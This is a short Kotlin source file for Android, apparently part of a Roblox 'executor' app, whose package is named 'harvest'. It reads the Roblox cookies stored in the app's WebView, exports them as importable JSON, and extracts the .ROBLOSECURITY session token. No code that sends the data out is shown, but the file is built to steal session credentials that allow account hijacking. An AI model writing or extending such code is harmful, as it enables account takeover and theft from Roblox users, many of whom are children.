package com.executor.harvest

import android.webkit.CookieManager
import org.json.JSONArray
import org.json.JSONObject

object CookieJar {

    private const val URL = "https://www.roblox.com"

    fun asJson(): String {
        val raw = CookieManager.getInstance().getCookie(URL) ?: return "[]"
        val out = JSONArray()
        raw.split("; ").forEach { pair ->
            val i = pair.indexOf('=')
            if (i > 0) {
                out.put(JSONObject().apply {
                    put("name", pair.substring(0, i).trim())
                    put("value", pair.substring(i + 1).trim())
                    put("domain", ".roblox.com")
                    put("path", "/")
                    put("secure", true)
                    put("httpOnly", true)
                })
            }
        }
        return out.toString()
    }

    fun primary(): String {
        val raw = CookieManager.getInstance().getCookie(URL) ?: return ""
        raw.split("; ").forEach { pair ->
            val i = pair.indexOf('=')
            if (i > 0 && pair.substring(0, i).trim().endsWith("ROBLOSECURITY")) {
                return pair.substring(i + 1).trim()
            }
        }
        return ""
    }

    fun importavel(): String = asJson()
}
